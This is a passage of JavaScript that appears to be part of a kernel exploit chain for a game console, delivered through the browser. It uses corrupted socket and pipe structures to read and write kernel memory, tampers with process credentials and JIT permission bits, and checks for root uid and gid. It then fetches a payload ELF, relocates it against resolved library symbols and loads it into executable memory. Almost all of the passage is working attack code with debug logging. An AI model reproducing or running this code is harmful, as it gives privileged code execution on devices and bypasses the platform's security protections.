      const r = [rv('pfd0'), rv('pfd1'), rv('pfd2'), rv('pfd3')];
      q.probeFdRet = r;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const rw = (x) => ((x & 2n) !== 0n ? 1 : 0);
      const fok = (r[0] === q.wantFake && r[1] === q.wantFake && r[2] === q.wantFake && r[3] === q.wantFake);
      p756Sync('P756D', `dmap=${h64(q.dmapBase)}|alias=${h64(q.dmapAlias)}|pteS=${h64(q.pteSVal)}|pteSRW=${rw(q.pteSVal)}|pteSAddr=${h64(q.pteSAddr)}|pteSLvl=${q.pteSLevel}|aliasLeaf=${h64(q.aliasLeafVal)}|aliasRW=${rw(q.aliasLeafVal)}|aliasAddr=${h64(q.aliasLeafAddr)}|aliasLvl=${q.aliasLeafLevel}|ptePageLeaf=${h64(q.ptePageLeafVal)}|ptePageRW=${rw(q.ptePageLeafVal)}|ptePageAddr=${h64(q.ptePageLeafAddr)}|ptePageLvl=${q.ptePageLevel}|pfd=${r.join(',')}|pfdFake=${fok ? 1 : 0}|want=${q.wantFake}|err=${err}`);
      q.phase = 'restore';
      return false;
    }
    if (ph === 'verify') {
      const err = p756ReadErrno(v, q);
      let post = [];
      try {
        const b = read_memory(q.drOut, 32, 'P756POST');
        post.push(p756U64(b, 0), p756U64(b, 8), p756U64(b, 16), p756U64(b, 24));
      } catch (e) { post = [0n, 0n, 0n, 0n]; }
      q.flagsPost = post;
      const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
      const wrOk = (q.writeRet.length === 4 && q.writeRet.every((x) => x === 0));
      q.verifyOk = match && wrOk;
      q.vPost = post; q.vMatch = match; q.vWrOk = wrOk;
      q.phase = 'restore_targets';
      q.restoreIdx = 0;
      q.restoreAllOk = true;
      q.restoreKind = 'K';
      q.restoreLast = null;
      q.restoreDid = false;
      return false;
    }
    if (ph === 'restore_targets' || ph === 'restore') {
      const err = p756ReadErrno(v, q);
      if (q.restoreDid) {
        let batchOk = true;
        let last = [-2, -2, -2, -2, -2, -2, -2, -2];
        for (let k = 0; k < q.restoreBatchN; k++) {
          const pfx = 'rs' + k;
          const r = [rv(pfx + 'Seek'), rv(pfx + 'W'), rv(pfx + 'Seek2'), rv(pfx + 'R'), rv(pfx + 'CmdW'), rv(pfx + 'CmdR'), rv(pfx + 'Submit'), rv(pfx + 'Sleep')];
          const ok = (r[0] === 0 && r[1] === P756_SZ && r[2] === 0 && r[3] === P756_SZ && r[4] === 0x1c && r[5] === 0x1c && r[6] === 0 && r[7] === 0);
          batchOk = batchOk && ok;
          last = r;
        }
        q.restoreAllOk = q.restoreAllOk && batchOk;
        q.restoreLast = last;
        q.restoreIdx += q.restoreBatchN;
        q.restoreDid = false;
        q.restoreBatchN = 0;
      }
      const total = (q.targets || []).length;
      if (q.restoreIdx >= total) {
        const uidR = rv('uidR2'), euidR = rv('euidR2'), gidR = rv('gidR2'), egidR = rv('egidR2');
        q.uidR2 = uidR; q.euidR2 = euidR; q.gidR2 = gidR; q.egidR2 = egidR;
        q.dbgRootFinal = (q.rootOk && uidR === 0 && euidR === 0 && gidR === 0 && egidR === 0);
        const rl = q.restoreLast || [-2, -2, -2, -2, -2, -2, -2, -2];
        const to = total === 0 ? true : q.restoreAllOk;
        if (q.restoreKind === 'K') {
          const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
          const post = q.vPost.length === 4 ? q.vPost : [0n, 0n, 0n, 0n];
          p756Sync('P756K', `alias=${h64(q.dmapAlias)}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|readMatch=${q.vMatch ? 1 : 0}|wrRet=${q.writeRet.join(',')}|restore=${rl.join(',')}|restoreOk=${to ? 1 : 0}|restored=${q.restoreIdx}/${total}|uidR=${uidR}|euidR=${euidR}|gidR=${gidR}|egidR=${egidR}|rootFinal=${q.dbgRootFinal ? 1 : 0}|verifyOk=${q.verifyOk ? 1 : 0}|err=${err}`);
        } else {
          p756Sync('P756R', `alias=${q.dmapAlias.toString(16)}|restore=${rl.join(',')}|restoreOk=${to ? 1 : 0}|restored=${q.restoreIdx}/${total}|uidR=${uidR}|euidR=${euidR}|gidR=${gidR}|egidR=${egidR}|rootFinal=${q.dbgRootFinal ? 1 : 0}|err=${err}`);
        }
        q.phase = 'cleanup';
      }
      return false;
    }
    if (ph === 'jit_cred') {
      const err = p756ReadErrno(v, q);
      let lo = -1, hi = -1;
      try { const b = read_memory(q.out1, 4, 'P756JCLO'); lo = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P756JCHI'); hi = p756U32(b, 0); } catch (e) {}
      q.liveCredLo = lo; q.liveCredHi = hi;
      const lc = (lo >= 0 && hi >= 0) ? (BigInt(lo >>> 0) | (BigInt(hi >>> 0) << 32n)) : 0n;
      q.liveCred = lc;
      q.liveCredOk = (lo >= 0 && hi >= 0 && lc >= 0xffff800000000000n && lc < 0xffffffffffffffffn && (lc & 7n) === 0n);
      q.phase = q.liveCredOk ? 'jit_read' : 'verify';
      p756Sync('P756J0', `proc=0x${q.curProc.toString(16)}|pucredAt=0x${BigInt.asUintN(64, q.curProc + 0x40n).toString(16)}|liveCred=0x${lc.toString(16)}|oldCred=0x${q.cred.toString(16)}|same=${(lc === q.cred && lc !== 0n) ? 1 : 0}|rd=${rv('jcLo')},${rv('jcHi')}|ok=${q.liveCredOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'jit_read') {
      const err = p756ReadErrno(v, q);
      let c1lo = -1, c1hi = -1, a80 = -1, a84 = -1, a88 = -1, a82 = -1;
      try { const b = read_memory(q.out1, 4, 'P756JC1L'); c1lo = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P756JC1H'); c1hi = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out3, 4, 'P756JA80'); a80 = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out4, 4, 'P756JA84'); a84 = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out5, 4, 'P756JA88'); a88 = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out6, 4, 'P756JA82'); a82 = p756U32(b, 0); } catch (e) {}
      q.jitC1Lo = c1lo >>> 0; q.jitC1Hi = c1hi >>> 0; q.jitA80 = a80 >>> 0; q.jitA84 = a84 >>> 0; q.jitA88 = a88 >>> 0; q.jitA82raw = a82 >>> 0;
      const rds = [rv('jrC1Lo'), rv('jrC1Hi'), rv('jrA80'), rv('jrA84'), rv('jrA88'), rv('jrA82')];
      q.jitReadOk = (rds.every((x) => x === 0) && c1lo >= 0 && c1hi >= 0 && a80 >= 0 && a84 >= 0 && a88 >= 0 && a82 >= 0);
      q.phase = q.jitReadOk ? 'kprep' : 'verify';
      if (q.jitReadOk) { q.kpStep = 'setup1'; q.kpMaster = -1; q.kpVictim = -1; q.kpPipe0 = -1; q.kpPipe1 = -1; q.kpSrc = null; q.kpPipeFile = 0n; q.kpKdata = 0n; q.kpWr = []; q.kpRd = [0n, 0n, 0n, 0n]; }
      const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
      p756Sync('P756J1', `cred=0x${q.liveCred.toString(16)}|c1=0x${hx(c1hi, 8)}${hx(c1lo, 8)}|a80=0x${hx(a80, 8)}|a84=0x${hx(a84, 8)}|a88=0x${hx(a88, 8)}|a82=0x${hx(a82, 8)}|rd=${rds.join(',')}|ok=${q.jitReadOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'jit_write') {
      const err = p756ReadErrno(v, q);
      let hb = -1, a82b = -1, lb = -1;
      try { const b = read_memory(q.out1, 4, 'P756JWRL'); lb = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P756JWRH'); hb = p756U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out3, 4, 'P756JWRA'); a82b = p756U32(b, 0); } catch (e) {}
      const w1 = rv('jwW1'), w2 = rv('jwW2');
      q.jitW1 = w1; q.jitW2 = w2; q.jitC1LoBack = lb >>> 0; q.jitC1HiBack = hb >>> 0; q.jitA82Back = a82b >>> 0;
      const hiByte = ((hb >>> 0) >>> 24) & 0xff;
      q.jitBitsOk = (w1 === 0 && w2 === 0 && (hiByte & 0x60) === 0x60 && (a82b & 0x80) !== 0);
      q.jxStep = 'create';
      q.phase = 'jit_exec';
      const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
      p756Sync('P756J2', `w1=${w1}|w2=${w2}|hiBefore=0x${hx(q.jitC1Hi, 8)}|hiAfter=0x${hx(hb, 8)}|b6f=0x${hx(hiByte, 2)}|bit61=${(hiByte & 0x20) ? 1 : 0}|bit62=${(hiByte & 0x40) ? 1 : 0}|a82=0x${hx(a82b, 8)}|exec80=${(a82b & 0x80) ? 1 : 0}|bitsOk=${q.jitBitsOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'kprep') {
      const err = p756ReadErrno(v, q);
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const isK = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      const toVerify = () => { q.jitDone = true; q.jxStep = 'done'; q.phase = 'verify'; };
      if (q.kpStep === 'setup1') {
        let f0 = -1, f1 = -1;
        try { const b = read_memory(q.sPage + 0x400, 8, 'P756KPF'); f0 = p756U32(b, 0) | 0; f1 = p756U32(b, 4) | 0; } catch (e) {}
        q.kpMaster = rv('kpSockM'); q.kpVictim = rv('kpSockV'); q.kpPipe0 = f0; q.kpPipe1 = f1;
        const pipeRet = rv('kpPipe');
        const ok = (pipeRet === 0 && q.kpMaster >= 0 && q.kpVictim >= 0 && f0 >= 0 && f1 >= 0);
        p756Sync('P756KP', `step=setup1|pipeRet=${pipeRet}|sockM=${q.kpMaster}|sockV=${q.kpVictim}|pipe=${f0},${f1}|ok=${ok ? 1 : 0}|err=${err}`);
        if (ok) q.kpStep = 'setup2'; else toVerify();
        return false;
      }
      if (q.kpStep === 'setup2') {
        const om = rv('kpOptM'), ov = rv('kpOptV');
        const ok = (om === 0 && ov === 0);
        p756Sync('P756KP', `step=setup2|optM=${om}|optV=${ov}|ok=${ok ? 1 : 0}|err=${err}`);
        if (ok) { q.kpStep = 'r_pfd'; q.kpRd = [q.curProc + 0x48n, q.curProc + 0x4cn, q.curProc + 0x48n, q.curProc + 0x4cn]; } else toVerify();
        return false;
      }
      if (q.kpStep === 'write') {
        const r0 = rv('kpWr0'), r1 = rv('kpWr1'), r2 = rv('kpWr2'), r3 = rv('kpWr3');
        q.kpPipeFile = q.kpFileP;
        q.kpKdata = BigInt.asUintN(64, 0xffffffff80ef0000n + q.slide);
        const ok = (r0 === 0 && r1 === 0 && r2 === 0 && r3 === 0 && q.kpMaster >= 0 && q.kpVictim >= 0 && q.kpPipe0 >= 0 && q.kpPipe1 >= 0 && isK(q.kpPipeFile) && isK(q.kpInpM) && isK(q.kpInpV));
        p756Sync('P756KP', `step=write|r=${r0},${r1},${r2},${r3}|pipeFile=${h64(q.kpPipeFile)}|kdata=${h64(q.kpKdata)}|ok=${ok ? 1 : 0}|err=${err}`);
        if (ok) { q.kpStep = 'diag'; } else toVerify();
        return false;
      }
      if (q.kpStep === 'diag') {
        const ret = rv('kpVer');
        let ptr = 0n, raw = [], rerr = '';
        try { const b = read_memory(q.sPage + 0x500, 8, 'P756VP'); ptr = p756U64(b, 0); } catch (e) { rerr += 'P:' + String((e && e.message) || e).slice(0, 32); }
        if (ptr > 0x1000n && ptr < 0x800000000000n) {
          try { const b = read_memory(ptr, 0x20, 'P756VB'); for (let i = 0; i < 8; i++) raw.push(p756U32(b, i * 4) >>> 0); } catch (e) { rerr += 'B:' + String((e && e.message) || e).slice(0, 32); }
        }
        q.kpVerRet = ret; q.kpVerPtr = ptr; q.kpVerRaw = raw;
        p756Sync('P756FW', `ret=${ret}|ptr=${h64(ptr)}|raw=${raw.map((x, i) => (i * 4) + ':0x' + (x >>> 0).toString(16)).join(',')}|rerr=${rerr}|ok=${(ret === 0 && raw.length >= 6) ? 1 : 0}|err=${err}`);
        q.phase = 'jit_write';
        return false;
      }
      let rb = null; try { rb = read_memory(q.drOut, 16, 'P756KPR'); } catch (e) {}
      const lo0 = rb ? p756U32(rb, 0) : 0, hi0 = rb ? p756U32(rb, 4) : 0;
      const lo1 = rb ? p756U32(rb, 8) : 0, hi1 = rb ? p756U32(rb, 12) : 0;
      const q0 = BigInt.asUintN(64, BigInt(lo0) | (BigInt(hi0) << 32n));
      const q1 = BigInt.asUintN(64, BigInt(lo1) | (BigInt(hi1) << 32n));
      const setRd = (a, b) => { q.kpRd = [a, a + 4n, b, b + 4n]; };
      const step = q.kpStep;
      if (step === 'r_pfd') {
        q.kpPFd = q0;
        p756Sync('P756KP', `step=r_pfd|pfd=${h64(q0)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_fdfiles'; setRd(q0, q0); } else toVerify();
      } else if (step === 'r_fdfiles') {
        q.kpFdFiles = q0;
        p756Sync('P756KP', `step=r_fdfiles|fdfiles=${h64(q0)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_fde_mv'; setRd(q0 + 8n + BigInt(q.kpMaster) * 0x30n, q0 + 8n + BigInt(q.kpVictim) * 0x30n); } else toVerify();
      } else if (step === 'r_fde_mv') {
        q.kpFdeM = q0; q.kpFdeV = q1;
        p756Sync('P756KP', `step=r_fde_mv|fdeM=${h64(q0)}|fdeV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_file_mv'; setRd(q0, q1); } else toVerify();
      } else if (step === 'r_file_mv') {
        q.kpFileM = q0; q.kpFileV = q1;
        p756Sync('P756KP', `step=r_file_mv|fileM=${h64(q0)}|fileV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_pcb_mv'; setRd(q0 + 0x18n, q1 + 0x18n); } else toVerify();
      } else if (step === 'r_pcb_mv') {
        q.kpPcbM = q0; q.kpPcbV = q1;
        p756Sync('P756KP', `step=r_pcb_mv|pcbM=${h64(q0)}|pcbV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_inp_mv'; setRd(q0 + 0x120n, q1 + 0x120n); } else toVerify();
      } else if (step === 'r_inp_mv') {
        q.kpInpM = q0; q.kpInpV = q1;
        p756Sync('P756KP', `step=r_inp_mv|inpM=${h64(q0)}|inpV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_fdep_cntm'; setRd(q.kpFdFiles + 8n + BigInt(q.kpPipe0) * 0x30n, q.kpFileM); } else toVerify();
      } else if (step === 'r_fdep_cntm') {
        q.kpFdeP = q0; q.kpCntM8 = q1;
        p756Sync('P756KP', `step=r_fdep_cntm|fdeP=${h64(q0)}|cntM8=${h64(q1)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_filep_cntv'; setRd(q0, q.kpFileV); } else toVerify();
      } else if (step === 'r_filep_cntv') {
        q.kpFileP = q0; q.kpCntV8 = q1;
        p756Sync('P756KP', `step=r_filep_cntv|fileP=${h64(q0)}|cntV8=${h64(q1)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_tclass'; setRd(q.kpInpM + 0xc0n, q.kpInpM + 0xc0n); } else toVerify();
      } else if (step === 'r_tclass') {
        q.kpTcOld8 = q0;
        const cntM = (q.kpCntM8 & 0xffffffffn) + 1n;
        const cntV = (q.kpCntV8 & 0xffffffffn) + 1n;
        q.kpWr = [
          { addr: q.kpInpM + 0x10n, val: BigInt.asUintN(64, q.kpInpV + 0x10n) },
          { addr: q.kpInpM + 0xc0n, val: BigInt.asUintN(64, (q.kpTcOld8 & 0xffffffff00000000n) | 0x13370000n) },
          { addr: q.kpFileM, val: BigInt.asUintN(64, (q.kpCntM8 & 0xffffffff00000000n) | cntM) },
          { addr: q.kpFileV, val: BigInt.asUintN(64, (q.kpCntV8 & 0xffffffff00000000n) | cntV) },
        ];
        q.kpStep = 'write';
        p756Sync('P756KP', `step=r_tclass|oldtclass=${h64(q0)}|cntM=${h64(q.kpCntM8)}|cntV=${h64(q.kpCntV8)}|err=${err}`);
      } else {
        p756Sync('P756KP', `step=unknown:${step}|err=${err}`);
        toVerify();
      }
      return false;
    }
    if (ph === 'jit_exec') {
      const err = p756ReadErrno(v, q);
      const toVerify = () => { q.jitDone = true; q.jxStep = 'done'; q.phase = 'verify'; };
      if (q.jxStep === 'create') {
        q.jxExecFd = rv('jxCreate');
        if (q.jxExecFd >= 0) q.jxStep = 'alias'; else toVerify();
        p756Sync('P756JX', `step=create|execFd=${q.jxExecFd}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'alias') {
        q.jxWriteFd = rv('jxAlias');
        if (q.jxWriteFd >= 0) q.jxStep = 'map'; else toVerify();
        p756Sync('P756JX', `step=alias|execFd=${q.jxExecFd}|writeFd=${q.jxWriteFd}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'map') {
        q.jxRxAddr = rv('jxMapX'); q.jxRwAddr = rv('jxMapW'); q.jxTrunc = rv('jxTrunc');
        const rxOk = Number.isSafeInteger(q.jxRxAddr) && q.jxRxAddr > 0x1000 && q.jxRxAddr < 0x20000000000000;
        const rwOk = Number.isSafeInteger(q.jxRwAddr) && q.jxRwAddr > 0x1000 && q.jxRwAddr < 0x20000000000000;
        if (rxOk && rwOk) {
          try {
            let elfBytes = null;
            let elfSrc = 'xhrtext';
            let elfErr = '';
            try {
              const x2 = new XMLHttpRequest();
              x2.open('GET', 'src/poc/probe757_payload.elf?t=' + Date.now(), false);
              x2.overrideMimeType('text/plain; charset=x-user-defined');
              x2.send(null);
              const st2 = x2.status;
              const tt = x2.responseText;
              if ((st2 === 200 || st2 === 0) && typeof tt === 'string' && tt.length === P756_ELF_LEN) {
                const out = new Uint8Array(tt.length);
                for (let i = 0; i < tt.length; i++) out[i] = tt.charCodeAt(i) & 0xff;
                elfBytes = out;
              } else {
                elfErr = 'tx:' + st2 + ':' + (typeof tt === 'string' ? tt.length : 'x');
              }
            } catch (e2) { elfErr = 'tx:' + String((e2 && e2.message) || e2).slice(0, 48); }
            q.elfSrc = elfSrc; q.elfErr = elfErr.slice(0, 112);
            if (!elfBytes) throw new Error('XHRFAIL');
            q.elfLen = elfBytes.length;
            const dv = new DataView(elfBytes.buffer, elfBytes.byteOffset, elfBytes.byteLength);
            const img = new Uint8Array(P756_IMG_SIZE);
            const magic = (elfBytes[0] | (elfBytes[1] << 8) | (elfBytes[2] << 16) | (elfBytes[3] << 24)) >>> 0;
            const etype = dv.getUint16(0x10, true), mach = dv.getUint16(0x12, true);
            q.elfType = etype;
            const entry = p756U64(elfBytes, 0x18);
            const phoff = p756U64(elfBytes, 0x20);
            const phentsize = dv.getUint16(0x36, true), phnum = dv.getUint16(0x38, true);
            q.elfMagic = magic; q.elfEntry = Number(entry); q.elfPhnum = phnum;
            let ok = (magic === 0x464c457f && (etype === 2 || etype === 3) && mach === 62 && phentsize === 56 && phnum >= 2 && entry >= 0n && entry < BigInt(P756_IMG_SIZE));
            let loads = 0, dynOff = -1, dynSize = 0, pFileszTotal = 0;
            if (ok) {
              for (let i = 0; i < phnum; i++) {
                const ph = Number(phoff) + i * phentsize;
                const ptype = dv.getUint32(ph, true);
                const poff = Number(p756U64(elfBytes, ph + 0x08));
                const pvaddr = Number(p756U64(elfBytes, ph + 0x10));
                const pfilesz = Number(p756U64(elfBytes, ph + 0x20));
                const pmemsz = Number(p756U64(elfBytes, ph + 0x28));
                if (ptype === 1) {
                  loads++;
                  if (poff + pfilesz > elfBytes.length || pvaddr + pmemsz > P756_IMG_SIZE || pfilesz > pmemsz) { ok = false; break; }
                  img.set(elfBytes.subarray(poff, poff + pfilesz), pvaddr);
                  pFileszTotal += pfilesz;
                } else if (ptype === 2) {
                  dynOff = pvaddr; dynSize = pfilesz;
                }
              }
            }
            if (ok) {
              img[0x5f000] = 0xb8; img[0x5f001] = 0x41; img[0x5f002] = 0x41; img[0x5f003] = 0x41; img[0x5f004] = 0x41; img[0x5f005] = 0xc3;
            }
            let rela = 0, relaSz = 0, relaEnt = 24;
            let symtab = 0, strtab = 0, strsz = 0, syment = 24;
            let jmprel = 0, pltrelsz = 0, pltrel = 0;
            if (ok && dynOff >= 0) {
              for (let off = dynOff; off + 0x10 <= dynOff + dynSize; off += 0x10) {
                const tag = p756U64(img, off), val = p756U64(img, off + 8);
                if (tag === 0n) break;
                if (tag === 2n) pltrelsz = Number(val);
                else if (tag === 5n) strtab = Number(val);
                else if (tag === 6n) symtab = Number(val);
                else if (tag === 7n) rela = Number(val);
                else if (tag === 8n) relaSz = Number(val);
                else if (tag === 9n) relaEnt = Number(val);
                else if (tag === 0xan) strsz = Number(val);
                else if (tag === 0xbn) syment = Number(val);
                else if (tag === 0x14n) pltrel = Number(val);
                else if (tag === 0x17n) jmprel = Number(val);
              }
            }
            const targets = native_context.targets;
            const libkBase = Number(targets.errno_fn) - impl.lk_errno;
            const libcBase = Number(targets.libc_strerror) - 0x7b5a0;
            const symMap = {};
            const symKeys = Object.keys(P756_SYMS);
            let resolved = 0, missing = '';
            for (let i = 0; i < symKeys.length; i++) {
              const n = symKeys[i];
              const ent = P756_SYMS[n];
              symMap[n] = (ent[0] === 0 ? libkBase : libcBase) + ent[1];
              resolved++;
            }
            const baseAligned = ((libkBase & 0xfff) === 0) && ((libcBase & 0xfff) === 0) &&
              libkBase >= 0x800000000 && libkBase < 0x900000000 && libcBase >= 0x800000000 && libcBase < 0x900000000;
            const notifyMatch = Number(symMap['sceKernelSendNotificationRequest']) === Number(targets.notify_fn);
            const strerrorMatch = Number(symMap['strerror']) === Number(targets.libc_strerror);
            q.resKBase = libkBase; q.resCBase = libcBase;
            q.resAligned = baseAligned; q.resNotifyMatch = notifyMatch; q.resStrerrorMatch = strerrorMatch;
            q.resMode = 'nidtab'; q.resCount = resolved; q.resErr = missing;
            q.resOk = (missing === '' && resolved === 24 && baseAligned && notifyMatch && strerrorMatch);
            const readStr = (off) => {
              let out = '';
              for (let k = 0; k < 64 && off + k < img.length; k++) {
                const c = img[off + k];
                if (c === 0) break;
                out += String.fromCharCode(c);
              }
              return out;
            };
            let appliedRel = 0, appliedSym = 0, other = 0, unresolved = 0;
            const applyTable = (tbl, sz) => {
              if (!tbl || !sz || sz % 24 !== 0) { if (sz) other++; return; }
              const n = sz / 24;
              for (let i = 0; i < n; i++) {
                const b = tbl + i * 24;
                const ro = Number(p756U64(img, b));
                const ri = p756U64(img, b + 8);
                const ra = p756U64(img, b + 16);
                const rtype = Number(ri & 0xffffffffn);
                const symidx = Number((ri >> 32n) & 0xffffffffn);
                if (ro + 8 > P756_IMG_SIZE) { other++; continue; }
                if (rtype === 8) {
                  p756PutU64(img, ro, BigInt.asUintN(64, BigInt(q.jxRxAddr) + ra));
                  appliedRel++;
                } else if (rtype === 1 || rtype === 6 || rtype === 7) {
                  if (!symtab || !strtab || !symidx || !syment) { unresolved++; continue; }
                  const symOff = symtab + symidx * syment;
                  if (symOff + 4 > P756_IMG_SIZE) { unresolved++; continue; }
                  const nameOff = p756U32(img, symOff) >>> 0;
                  const name = readStr(strtab + nameOff);
                  const addr = symMap[name];
                  if (((typeof addr === 'number' && Number.isSafeInteger(addr)) || typeof addr === 'bigint')) {
                    p756PutU64(img, ro, rtype === 1 ? BigInt.asUintN(64, BigInt(addr) + ra) : BigInt(addr));
                    appliedSym++;
                  } else unresolved++;
                } else other++;
              }
            };
            if (ok) {
              applyTable(rela, relaSz);
              if (pltrel === 7) applyTable(jmprel, pltrelsz); else if (pltrelsz) other++;
            }
            ok = ok && loads === 3 && appliedRel === 140 && appliedSym === 24 && other === 0 && unresolved === 0;
            q.elfLoads = loads; q.elfRela = appliedRel; q.elfSym = appliedSym; q.elfUnresolved = unresolved; q.elfOther = other; q.elfPfilesz = pFileszTotal;
            q.elfOk = ok;
            q.jxEntry = ok ? (q.jxRxAddr + Number(entry)) : 0;
            if (ok) {
              // probe757: v0.28 outer already has native 14.00 kernel offsets and v0.27+ elfldr_spawn (breakat libkernel+15 then eboot main_offset 63), spawning socksrv in its own process.
              // Skip payload_terminate dlsym at 0x2f5 so payload_init returns to the probe after outer main injects bootstrap. (jmp 0x311 xor eax,eax; epilogue ret)
              img[0x2f5] = 0xe9; img[0x2f6] = 0x17; img[0x2f7] = 0x00; img[0x2f8] = 0x00; img[0x2f9] = 0x00;
              q.jxImg = img; q.jxOff = 0; q.jxChunksOk = 0;
              p756StageBufs(q, 0);
              q.jxWrote = true;
              q.rbExp0 = BigInt.asUintN(64, BigInt(q.jxRxAddr) + 0x13732n);
              q.rbExp1 = 0x8000005fn; // fixed image constant at 0x13458 (0x13460 relocation is outside the 16-byte rbW0 block)
              q.rbExp2 = BigInt(symMap['malloc']);
              q.rbExp3 = BigInt(symMap['memcpy']);
            } else { q.jxImg = null; q.jxWrote = false; }
          } catch (e) { q.jxWrote = false; q.elfOk = false; q.jxEntry = 0; q.jxImg = null; }
          try {
            const rp = q.sPage;
            q.notifyPtr = rp;
            write_buffer(rp, new Uint8Array(0xc30));
            write32(rp + 0x10, 0xffffffff);
            write32(rp + 0x2c, 1);
            write_string(rp + 0x2d, 'FORGE ELF SYM HOME');
            write_string(rp + 0x42d, 'cxml://psnotification/tex_icon_system');
            q.notifyPrep = true;
          } catch (e) { q.notifyPrep = false; }
          try {
            const cp = q.drOut;
            q.ctxPtr = cp;
            write_buffer(cp, new Uint8Array(0x100));
            write64(cp + 0x00, P756_MAGIC);
            write64(cp + 0x08, q.out1);
            write64(cp + 0x18, native_context.targets.syscall_wrapper);
            write64(cp + 0x20, 0);
            write64(cp + 0x28, q.notifyPtr);
            write64(cp + 0x30, q.pid);
            write64(cp + 0x48, 1000);
            write64(cp + 0x58, 500500);
            q.ctxPrep = true;
          } catch (e) { q.ctxPrep = false; }
          if (q.jxWrote && q.notifyPrep && q.ctxPrep && q.elfOk && q.jxTrunc === 0) q.jxStep = 'write'; else toVerify();
        } else toVerify();
        p756Sync('P756JX', `step=map|rx=0x${q.jxRxAddr.toString(16)}|rw=0x${q.jxRwAddr.toString(16)}|rxOk=${rxOk ? 1 : 0}|rwOk=${rwOk ? 1 : 0}|trunc=${q.jxTrunc}|wrote=${q.jxWrote ? 1 : 0}|img=0x${P756_IMG_SIZE.toString(16)}|copyRounds=${P756_COPY_ROUNDS}|src=${q.elfSrc}|len=${q.elfLen}|xfErr=${q.elfErr}|elfOk=${q.elfOk ? 1 : 0}|eType=${q.elfType}|eEntry=0x${q.elfEntry.toString(16)}|ePh=${q.elfPhnum}|loads=${q.elfLoads}|pFilesz=0x${q.elfPfilesz.toString(16)}|rela=${q.elfRela}|sym=${q.elfSym}|unres=${q.elfUnresolved}|other=${q.elfOther}|res=${q.resMode}|resOk=${q.resOk ? 1 : 0}|resCnt=${q.resCount}|resErr=${q.resErr}|al=${q.resAligned ? 1 : 0}|nm=${q.resNotifyMatch ? 1 : 0}|sm=${q.resStrerrorMatch ? 1 : 0}|libk=0x${q.resKBase.toString(16)}|libc=0x${q.resCBase.toString(16)}|nprep=${q.notifyPrep ? 1 : 0}|cprep=${q.ctxPrep ? 1 : 0}|ctx=0x${q.ctxPtr.toString(16)}|entry=0x${q.jxEntry.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'write') {
        const off = q.jxOff;
        const segOffs = [0, 0x4000, 0x8000, 0xa000];
        const lens = [0x4000, 0x4000, 0x2000, 0x2000];
        let ok = true, dbg = '';
        for (let i = 0; i < 4; i++) {
          const s1 = rv('jxS' + i), ww = rv('jxW' + i);
          if (s1 !== off + segOffs[i] || ww !== lens[i]) { ok = false; dbg += '|' + i + ':' + s1 + ',' + ww; }
        }
        if (ok) {
          q.jxChunksOk++;
          q.jxOff += P756_STEP;
          if (q.jxOff < P756_IMG_SIZE) p756StageBufs(q, q.jxOff);
          else q.jxStep = 'final';
        } else toVerify();
        if (!ok || q.jxChunksOk <= 2 || q.jxChunksOk % 20 === 0 || q.jxStep === 'final') {
          p756Sync('P756JX', `step=write|rounds=${q.jxChunksOk}|off=0x${q.jxOff.toString(16)}|ok=${ok ? 1 : 0}${dbg}|want=${P756_COPY_ROUNDS}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        }
        return false;
      }
      if (q.jxStep === 'final') {
        const s2 = rv('jxWSeekAll'), rr = rv('jxWRead');
        q.jxCopied = (s2 === 0 && rr === P756_IMG_SIZE);
        if (q.jxCopied) q.jxStep = 'rbcheck'; else toVerify();
        p756Sync('P756JX', `step=final|seek=${s2}|r=${rr}|want=${P756_IMG_SIZE}|ok=${q.jxCopied ? 1 : 0}|rounds=${q.jxChunksOk}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'rbcheck') {
        const s0 = rv('rbS0'), w0 = rv('rbW0'), s1 = rv('rbS1'), w1 = rv('rbW1'), s2 = rv('rbS2'), rr = rv('rbR');
        const s3 = rv('rbS3'), rxWr = rv('rbXW'); q.rxWr = rxWr;
